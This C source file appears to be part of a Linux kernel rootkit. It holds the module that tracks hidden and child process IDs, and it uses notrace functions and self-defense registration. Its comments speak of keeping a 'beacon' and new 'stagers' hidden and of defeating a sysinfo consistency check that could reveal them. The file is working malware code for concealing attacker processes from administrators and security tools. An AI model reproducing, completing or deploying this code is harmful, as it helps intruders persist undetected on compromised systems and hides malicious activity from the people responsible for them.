#include "../include/core.h"
#include "../include/hidden_pids.h"
#include "../include/selfdefense.h"

int child_pids[MAX_HIDDEN_PIDS*128];
int hidden_pids[MAX_HIDDEN_PIDS];
u64 hidden_start_times[MAX_HIDDEN_PIDS];
u64 child_start_times[MAX_CHILD_PIDS];
int hidden_count = 0;
int child_count = 0;
static DEFINE_SPINLOCK(hidden_pids_lock);

static notrace u64 pid_start_time(const struct task_struct *t);
static notrace void child_prune_locked(void);

notrace int hidden_pid_count(void)
{
    unsigned long flags;
    int count;

    spin_lock_irqsave(&hidden_pids_lock, flags);
    count = hidden_count;
    spin_unlock_irqrestore(&hidden_pids_lock, flags);

    return count;
}

notrace int child_pid_count(void)
{
    unsigned long flags;
    int count;

    spin_lock_irqsave(&hidden_pids_lock, flags);
    count = child_count;
    spin_unlock_irqrestore(&hidden_pids_lock, flags);

    return count;
}

/* U6 fix: count only PIDs that are still alive. The arrays keep dead
 * entries forever (no eviction), so raw counts over-report and skew the
 * sysinfo reconciliation oracle. */
notrace int hidden_live_count(void)
{
    unsigned long flags;
    int i, live = 0;

    rcu_read_lock();
    spin_lock_irqsave(&hidden_pids_lock, flags);
    for (i = 0; i < hidden_count; i++) {
        if (hidden_pids[i] > 0 && pid_task(find_vpid(hidden_pids[i]), PIDTYPE_PID))
            live++;
    }
    for (i = 0; i < child_count; i++) {
        if (child_pids[i] > 0 && pid_task(find_vpid(child_pids[i]), PIDTYPE_PID))
            live++;
    }
    spin_unlock_irqrestore(&hidden_pids_lock, flags);
    rcu_read_unlock();

    return live;
}

notrace int hidden_pids_snapshot(int *dst, int max_entries)
{
    unsigned long flags;
    int n;

    if (!dst || max_entries <= 0)
        return 0;

    spin_lock_irqsave(&hidden_pids_lock, flags);
    n = hidden_count;
    if (n > MAX_HIDDEN_PIDS)
        n = MAX_HIDDEN_PIDS;
    if (n > max_entries)
        n = max_entries;
    if (n > 0)
        memcpy(dst, hidden_pids, n * sizeof(int));
    spin_unlock_irqrestore(&hidden_pids_lock, flags);

    return n;
}

notrace int child_pids_snapshot(int *dst, int max_entries)
{
    unsigned long flags;
    int n;

    if (!dst || max_entries <= 0)
        return 0;

    spin_lock_irqsave(&hidden_pids_lock, flags);
    n = child_count;
    if (n > MAX_CHILD_PIDS)
        n = MAX_CHILD_PIDS;
    if (n > max_entries)
        n = max_entries;
    if (n > 0)
        memcpy(dst, child_pids, n * sizeof(int));
    spin_unlock_irqrestore(&hidden_pids_lock, flags);

    return n;
}

notrace void add_child_pid(int pid) {
    unsigned long flags;
    int i;
    struct task_struct *task;
    struct task_struct *leader;
    u64 start_time_ns = 0;

    if (pid <= 0)
        return;

    rcu_read_lock();
    task = pid_task(find_vpid(pid), PIDTYPE_PID);
    if (task) {
        leader = rcu_dereference(task->group_leader);
        if (!leader)
            leader = task;
#if LINUX_VERSION_CODE >= KERNEL_VERSION(3,17,0)
        start_time_ns = leader->start_time;
#else
        {
            struct timespec st = leader->start_time;
            start_time_ns = (u64)st.tv_sec * NSEC_PER_SEC + st.tv_nsec;
        }
#endif
    }
    rcu_read_unlock();

    spin_lock_irqsave(&hidden_pids_lock, flags);
    for (i = 0; i < child_count; i++) {
        if (child_pids[i] == pid) {
            if (start_time_ns)
                child_start_times[i] = start_time_ns;
            goto out;
        }
    }

    if (child_count >= MAX_HIDDEN_PIDS * 128)
        child_prune_locked();
    if (child_count < MAX_HIDDEN_PIDS*128) {
        child_pids[child_count++] = pid;
        child_start_times[child_count - 1] = start_time_ns;
    }
out:
    spin_unlock_irqrestore(&hidden_pids_lock, flags);
}

static notrace void child_prune_locked(void)
{
    int i, w = 0;

    for (i = 0; i < child_count; i++) {
        struct task_struct *t;
        bool keep;

        rcu_read_lock();
        t = pid_task(find_vpid(child_pids[i]), PIDTYPE_PID);
        if (t) {
            struct task_struct *l = rcu_dereference(t->group_leader);
            if (l)
                t = l;
        }
        keep = t && (!child_start_times[i] ||
                     pid_start_time(t) == child_start_times[i]);
        rcu_read_unlock();
        if (keep) {
            child_pids[w] = child_pids[i];
            child_start_times[w] = child_start_times[i];
            w++;
        }
    }
    child_count = w;
}

notrace int is_child_pid(int pid) {
    unsigned long flags;
    int i;
    int found = 0;
    u64 st = 0;

    if (pid <= 0)
        return 0;

    spin_lock_irqsave(&hidden_pids_lock, flags);
    for (i = 0; i < child_count; i++) {
         if (child_pids[i] == pid) {
             found = 1;
             st = child_start_times[i];
             break;
         }
    }
    spin_unlock_irqrestore(&hidden_pids_lock, flags);

    if (found && st) {
        struct task_struct *t;

        rcu_read_lock();
        t = pid_task(find_vpid(pid), PIDTYPE_PID);
        if (t) {
            struct task_struct *l = rcu_dereference(t->group_leader);
            if (l)
                t = l;
            if (pid_start_time(t) != st)
                found = 0;
        }
        rcu_read_unlock();
    }
    return found;
}

/* Start-time capture with the <3.17 timespec split (mirrors add_hidden_pid). */
static notrace u64 pid_start_time(const struct task_struct *t)
{
#if LINUX_VERSION_CODE >= KERNEL_VERSION(3,17,0)
    return t->start_time;
#else
    return (u64)t->start_time.tv_sec * NSEC_PER_SEC + t->start_time.tv_nsec;
#endif
}

/* Evict dead or PID-reused entries. Called with hidden_pids_lock held and
 * only when the table is full, so a long-lived beacon cannot silently stop
 * hiding new stagers once 128 slots are consumed. */
static notrace void hidden_prune_locked(void)
{
    int i, w = 0;

    for (i = 0; i < hidden_count; i++) {
        struct task_struct *t;
        bool keep;

        rcu_read_lock();
        t = pid_task(find_vpid(hidden_pids[i]), PIDTYPE_PID);
        if (t) {
            struct task_struct *l = rcu_dereference(t->group_leader);
            if (l)
                t = l;
        }
        keep = t && (!hidden_start_times[i] ||
                     pid_start_time(t) == hidden_start_times[i]);
        rcu_read_unlock();
        if (keep) {
            hidden_pids[w] = hidden_pids[i];
            hidden_start_times[w] = hidden_start_times[i];
            w++;
        }
    }
    hidden_count = w;
}

notrace void add_hidden_pid(int pid) {
    unsigned long flags;
    int i;
    struct task_struct *task;
    struct task_struct *leader;
    struct task_struct *task_ref = NULL;
    u64 start_time_ns = 0;

    if (pid <= 0)
        return;

    rcu_read_lock();
    task = pid_task(find_vpid(pid), PIDTYPE_PID);
    if (task) {
        leader = rcu_dereference(task->group_leader);
        if (!leader)
            leader = task;
#if LINUX_VERSION_CODE >= KERNEL_VERSION(3,17,0)
        /* >=3.17 (all mainline targets 4.4/5.4/5.10/5.15/6.x):
         * start_time changed from struct timespec to u64 monotonic ns
         * in mainline commit 5048f0e (v3.17). Direct access is safe
         * inside rcu_read_lock(). No READ_ONCE needed (rcu barriers). */
        start_time_ns = leader->start_time;
#else
        /* <3.17: RHEL7/CentOS7 3.10.0 — start_time is still struct
         * timespec (RHEL7 did not backport the 3.17 u64 migration). */
        {
            struct timespec st = leader->start_time;
            start_time_ns = (u64)st.tv_sec * NSEC_PER_SEC + st.tv_nsec;
        }
#endif
        get_task_struct(task);
        task_ref = task;
    }
    rcu_read_unlock();

    spin_lock_irqsave(&hidden_pids_lock, flags);
    for (i = 0; i < hidden_count; i++) {
         if (hidden_pids[i] == pid) {
             if (start_time_ns)
                 hidden_start_times[i] = start_time_ns;
             goto out;
         }
    }

    if (hidden_count >= MAX_HIDDEN_PIDS)
        hidden_prune_locked();
    if (hidden_count < MAX_HIDDEN_PIDS) {
        hidden_pids[hidden_count++] = pid;
        hidden_start_times[hidden_count - 1] = start_time_ns;
    }
out:
    spin_unlock_irqrestore(&hidden_pids_lock, flags);

    if (task_ref) {
        sd_register_hidden_task(task_ref);
        put_task_struct(task_ref);
    }
}

notrace int is_hidden_pid(int pid) {
    unsigned long flags;
    int i;
    int found = 0;
    u64 st = 0;

    if (pid <= 0)
        return 0;

    spin_lock_irqsave(&hidden_pids_lock, flags);
    for (i = 0; i < hidden_count; i++) {
         if (hidden_pids[i] == pid) {
             found = 1;
             st = hidden_start_times[i];
             break;
         }
    }
    spin_unlock_irqrestore(&hidden_pids_lock, flags);

    if (found && st) {
        struct task_struct *t;

        rcu_read_lock();
        t = pid_task(find_vpid(pid), PIDTYPE_PID);
        if (t) {
            struct task_struct *l = rcu_dereference(t->group_leader);
            if (l)
                t = l;
            if (pid_start_time(t) != st)
                found = 0;  /* pid reused by a different process */
        }
        rcu_read_unlock();
    }
    return found;
}

notrace int pid_is_thread(int tid) {
    struct task_struct *task;
    int tgid = 0;

    if (tid <= 0)
        return 0;

    rcu_read_lock();
    task = pid_task(find_vpid(tid), PIDTYPE_PID);
    if (task)
        tgid = task->tgid;
    rcu_read_unlock();

    if (tgid == 0 || tgid == tid)
        return 0;

    return is_hidden_pid(tgid) || is_child_pid(tgid);
}
